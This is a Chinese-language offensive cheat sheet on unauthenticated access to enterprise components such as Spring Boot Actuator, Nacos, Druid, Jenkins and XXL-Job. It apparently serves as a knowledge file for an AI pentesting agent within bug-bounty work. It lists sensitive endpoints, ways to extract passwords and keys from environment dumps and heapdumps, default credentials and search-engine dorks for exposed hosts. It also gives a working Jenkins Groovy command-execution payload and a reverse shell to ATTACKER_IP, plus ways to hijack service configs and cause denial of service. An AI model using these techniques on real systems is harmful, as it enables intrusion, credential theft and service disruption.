# 企业基础组件未授权访问

> SRC 出现频率最高的漏洞类型之一。不需要任何 Web 漏洞——只需要运维部署了这些组件但忘了加鉴权。
> 这些路径和利用方式 AI 训练数据中几乎没有，属于必须内置的特定知识。

---

## 一、优先级速判

对每个发现的端点快速判断影响：

```
看到什么 → 能干什么 → 什么等级

Spring Boot Actuator /env → 环境变量含所有密码/AK/SK → P0
Druid /druid/sql.html → 看所有SQL执行记录(含参数) → P0
Nacos 未授权 → 读所有服务配置(含DB密码/Redis密码) → P0
Jenkins /script → 执行Groovy脚本 → RCE → P0
Swagger /v2/api-docs → 全量API+参数 → P0
XXL-Job 未授权 → 执行任意任务=命令执行 → P0
Kibana 未授权 → 搜索ES数据=业务数据泄露 → P0
Grafana 未授权 → 看所有监控面板+数据源 → P1
Harbor 未授权 → 拉镜像=源码泄露 → P1
Nexus 未授权 → 下载制品 → P1
Apollo 未授权 → 读配置 → P1
SkyWalking/Zipkin → 链路追踪数据 → P1
Consul/Etcd → KV配置 → P0
RabbitMQ → 读/投毒消息队列 → P1
Prometheus → 监控数据 → P2
```

---

## 二、Spring Boot Actuator

### 2.1 端点清单

```
/actuator
/actuator/env                    ← 环境变量（含DB密码、Redis密码、AK/SK）★ P0
/actuator/env/{property}         ← 单个环境变量
/actuator/configprops            ← 所有@ConfigurationProperties
/actuator/beans                  ← 所有Spring Bean
/actuator/mappings               ← 所有@RequestMapping路由
/actuator/httptrace              ← 最近HTTP请求（含Header/Cookie）
/actuator/heapdump               ← 堆转储（含运行时变量=密码！）★ P0
/actuator/threaddump             ← 线程转储
/actuator/logfile                ← 日志文件
/actuator/loggers                ← 日志配置
/actuator/info                   ← 应用信息
/actuator/health                 ← 健康检查
/actuator/metrics                ← 指标
/actuator/scheduledtasks         ← 定时任务
/actuator/conditions             ← 自动配置条件
/actuator/sessions               ← Spring Session数据
/actuator/gateway/routes         ← Spring Cloud Gateway路由 ★ P0
/actuator/gateway/globalfilters  ← Gateway全局过滤器

# 如果用了Spring Boot Admin:
/instances
/applications
```

### 2.2 利用方式

```
/env → 拿到所有密码、密钥、连接串:
  DB_PASSWORD=xxx
  REDIS_PASSWORD=xxx
  AWS_ACCESS_KEY_ID=AKIAxxx
  SECRET_KEY=xxx
  JWT_SECRET=xxx
  → 等于拿到了整个技术栈的所有凭据

/heapdump:
  下载 heapdump 文件 → Eclipse Memory Analyzer 打开
  → 搜索 "password" "secret" "token" "AKIA"
  → 堆中保留的运行时变量包含所有密码的明文

/gateway/routes (Spring Cloud Gateway):
  → 查看所有路由规则
  → 可能发现内部服务地址 → 直接访问

/mappings:
  → 全量API路由+方法 → 等于拿到攻击手册
  → 特别注意 /admin /internal /management 前缀的路由
```

---

## 三、Druid Monitor（阿里连接池监控）

### 3.1 端点

```
/druid/index.html           ← 主面板
/druid/login.html           ← 登录（很多部署根本不用）
/druid/sql.html             ← ★ SQL执行监控 — 所有SQL语句+参数+耗时
/druid/weburi.html          ← ★ URI监控 — 所有请求URI
/druid/websession.html      ← Session监控 — Session数据
/druid/spring.html          ← Spring监控 — Bean详情
/druid/webapp.html          ← Web应用信息
/druid/datasource.html      ← 数据源配置（含连接串）
/druid/basic.json           ← JSON格式数据
/druid/stat.json            ← 统计JSON
```

### 3.2 利用

```
/sql.html:
  → 直接看到所有执行的SQL，含WHERE条件的具体参数值
  → 例如: SELECT password FROM users WHERE id=123
  → 等于实时监控数据库操作 → 可能看到用户密码/支付信息等

/weburi.html:
  → 看到所有有人访问过的URI+参数
  → 包括: 内部API、管理接口、隐藏功能
  → 包括URL中的token/session参数

/websession.html:
  → 直接看到Session中的属性值
  → 如果Session存了用户信息 → 全量泄露
```

---

## 四、Nacos（阿里注册/配置中心）

### 4.1 端点

```
/nacos/                                        ← 控制台
/nacos/v1/auth/users?pageNo=1&pageSize=100     ← ★ 用户列表（含密码）
/nacos/v1/cs/configs?dataId=&group=&pageNo=1&pageSize=100 ← ★ 所有配置
/nacos/v1/ns/service/list?pageNo=1&pageSize=100  ← 所有服务列表
/nacos/v1/ns/instance/list?serviceName=xxx      ← 服务实例
/nacos/v1/ns/raft/leader                       ← Raft Leader
```

### 4.2 利用

```
用户列表 → 看到所有Nacos用户的用户名和密码（可能是BCrypt hash）
配置列表 → 所有微服务的配置文件
  → DB连接串: jdbc:mysql://... user=root password=xxx
  → Redis密码: spring.redis.password=xxx
  → 各种Secret: aliyun.access-key=xxx
  → 等于找到所有微服务的凭据宝库

Nacos API 未授权:
  → 可以修改配置 → 修改DB连接串 → 重定向到攻击者控制的DB
  → 注册恶意服务 → 劫持服务调用
```

---

## 五、Swagger / OpenAPI

### 5.1 端点清单

```
/swagger-ui.html
/swagger-ui/index.html
/swagger/index.html
/swagger-resources
/swagger-resources/configuration/ui
/swagger-resources/configuration/security
/v2/api-docs                    ← Swagger 2.0
/v3/api-docs                    ← OpenAPI 3.0
/api-docs
/api.html
/doc.html
/swagger.json
/swagger.yaml
/openapi.json
/api/swagger.json
/api-docs/swagger.json
```

### 5.2 利用

```
/v2/api-docs 返回的 JSON 包含:
  → 所有API路径: /api/users/{id}, /api/orders, /api/admin/deleteUser
  → 每个API的参数名+类型+是否必填
  → 每个API的认证方式
  → 响应模型 → 数据字段名+类型
  → 等于一本完整的攻击手册

特别注意:
  → 命名中有 admin/delete/internal 的端点
  → 参数中有 userId/orderId/phone/email → IDOR候选
  → POST/PUT/PATCH → 有写入操作的端点
  → 参数中 isAdmin/role/status → 越权候选
```

---

## 六、Jenkins

### 6.1 端点

```
/jenkins/
/jenkins/script               ← ★ Script Console → Groovy RCE
/jenkins/manage
/jenkins/computer/
/jenkins/configureSecurity/
/jenkins/user/admin/
/jenkins/credentials/
/jenkins/job/
/jenkins/view/
/jenkins/pluginManager/
/jenkins/log/
```

### 6.2 利用

```
无鉴权访问 /jenkins/:
  → /jenkins/script → Groovy Script Console
    → println "whoami".execute().text
    → 直接RCE！

  → /jenkins/credentials/ → 查看所有凭据（Git密码/SSH Key/API Token）
  → /jenkins/job/ → 查看构建日志（含构建参数=可能含密码）
  → /jenkins/computer/ → 管理节点 → 可以执行命令

Groovy RCE Payload:
  def sout = new StringBuilder(), serr = new StringBuilder()
  def proc = 'whoami'.execute()
  proc.consumeProcessOutput(sout, serr)
  proc.waitForOrKill(1000)
  println "out> $sout err> $serr"

反弹Shell:
  String host="ATTACKER_IP"
  int port=4444
  String cmd="/bin/bash"
  Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start()
  Socket s=new Socket(host,port)
  def pi=s.getInputStream(),pe=s.getOutputStream(),po=p.getInputStream()
  while(!s.isClosed()){while(pi.available()>0)po.write(pi.read());while(p.getInputStream().available()>0)pe.write(p.getInputStream().read())}
```

---

## 七、XXL-Job（分布式任务调度）

### 7.1 端点

```
/xxl-job-admin/
/xxl-job-admin/toLogin
/xxl-job-admin/jobinfo              ← 任务列表
/xxl-job-admin/joblog               ← 执行日志
/xxl-job-admin/userlist             ← 用户列表
/xxl-job-admin/registry             ← 执行器注册信息
/xxl-job-admin/jobgroup             ← 执行器组
/xxl-job-admin/run                  ← 触发任务执行
```

### 7.2 利用

```
未授权进入后台:
  → 查看现有任务 → 特别是"执行Shell/Python脚本"类型的任务
  → 修改任务 → 将脚本改为反弹Shell
  → 手动触发执行 → RCE

GLUE模式 (Groovy脚本任务):
  → 直接编辑GLUE代码 → 写Groovy RCE
  → 同Jenkins Groovy Script Console

默认口令:
  admin/123456 (XXL-Job默认)
```

---

## 八、其他组件速查

### 8.1 Apollo（携程配置中心）

```
/apollo/
/apollo/portal
/apollo/configs
/apollo/apps

利用: 读所有应用配置 → 等同Nacos → DB/Redis/密钥全泄露
默认: apollo/admin
```

### 8.2 SkyWalking

```
/skywalking/
/graphql (SkyWalking API) → 全量追踪数据
/trace  → 每次请求的完整调用链+参数
```

### 8.3 Kibana

```
/app/kibana
/_plugin/kibana/
/kibana/

利用: 搜索ES索引 → 业务数据(用户/订单/日志)直接可查
      GET /_cat/indices → 列出所有索引
      GET /index_name/_search → 搜索数据
```

### 8.4 Grafana

```
/grafana/
/grafana/login

利用: 查看所有Dashboard → 业务指标/数据库连接数/请求量
      查看Data Sources → 数据库/ES/Prometheus的连接信息
默认: admin/admin
```

### 8.5 RabbitMQ Management

```
/rabbitmq/
/api/queues         ← 队列列表+消息数量
/api/exchanges      ← 交换机
/api/connections    ← 连接信息

利用: 读队列消息内容(可能含业务数据)
      清空队列(DoS)
```

### 8.6 Harbor（镜像仓库）

```
/harbor/
/harbor/projects
/api/v2.0/projects

利用: 浏览所有项目 → 拉取镜像 → docker history → 源码+构建参数
      → 搜索镜像中的 .env / config / password
```

### 8.7 Nexus（制品仓库）

```
/nexus/
/service/rest/v1/components
/repository/

利用: 下载所有制品(JAR/WAR/ZIP) → 反编译源码
      → 搜索配置文件中的密码
```

### 8.8 Consul

```
/ui/
/v1/kv/              ← 所有KV配置
/v1/agent/services   ← 所有注册服务
/v1/agent/members    ← 集群成员+IP

利用: /v1/kv/ → 读配置 → DB密码/密钥
      /v1/agent/services → 内部服务IP+端口
```

### 8.9 Etcd

```
/v2/keys/            ← KV存储
/v3/keys/
/version
/health

利用: /v2/keys/ → 读所有配置 → 等同Consul
```

### 8.10 Prometheus

```
/targets             ← 监控目标列表(内网IP+端口)
/metrics             ← 所有指标
/api/v1/query        ← 查询接口

利用: /targets → 内网IP+端口 → 发现内网服务
      /metrics → JVM内存/应用指标/Go运行时
```

### 8.11 Zipkin

```
/zipkin/
/api/v2/traces       ← 所有链路追踪
/api/v2/spans        ← Span数据
/api/v2/services     ← 服务列表
/api/v2/dependencies ← 服务依赖图

利用: 链路追踪数据含请求路径+参数+响应状态
```

### 8.12 Dubbo Admin

```
/dubbo-admin/
/api/services
/api/routes

利用: 服务治理 → 修改路由 → 流量劫持
      禁用Provider → DoS
```

### 8.13 Sentinel Dashboard

```
/sentinel/
/sentinel/dashboard

利用: 流量控制面板 → 修改限流规则 → 放行攻击流量
      降级规则 → DoS业务
```

---

## 九、全网搜索技巧

```
全局搜索这些指纹（非侵入性探测）:

Fofa:
  app="Spring Boot Actuator" && country="CN"
  app="Druid Monitor"
  app="Nacos"
  app="XXL-Job"

Shodan:
  http.title:"Spring Boot Actuator"
  http.title:"Druid Monitor"
  http.title:"Nacos"
  http.title:"Jenkins"
  
Google Dork:
  intitle:"Druid Monitor"
  intitle:"Nacos"
  inurl:"/actuator/env"
  inurl:"/swagger-ui.html"
  inurl:"/druid/index.html"
```

---

## 十、检测流程

```
Step 1: 发现端口/子域名
  → 端口扫描: 默认端口(8080/8081/8088/8848/9090/5601/3000/15672/9411)
  → 子域名: jenkins/gitlab/nacos/admin/monitor/kibana/grafana

Step 2: 路径探测
  → payloads/enterprise/endpoints.txt × 所有发现的Web服务
  → 200 → 进入Step 3
  → 404 -> 下一个

Step 3: 检查鉴权
  → 200 + 无需登录 → 未授权确认
  → 302跳转到登录页 → 有鉴权 → 尝试默认口令
  → 401/403 → 有鉴权

Step 4: 评估影响
  → 每类组件的具体利用见上方
  → 记录到 memory.md
```

---

*组件版本截至2026年，路径可能因版本不同而略有差异*
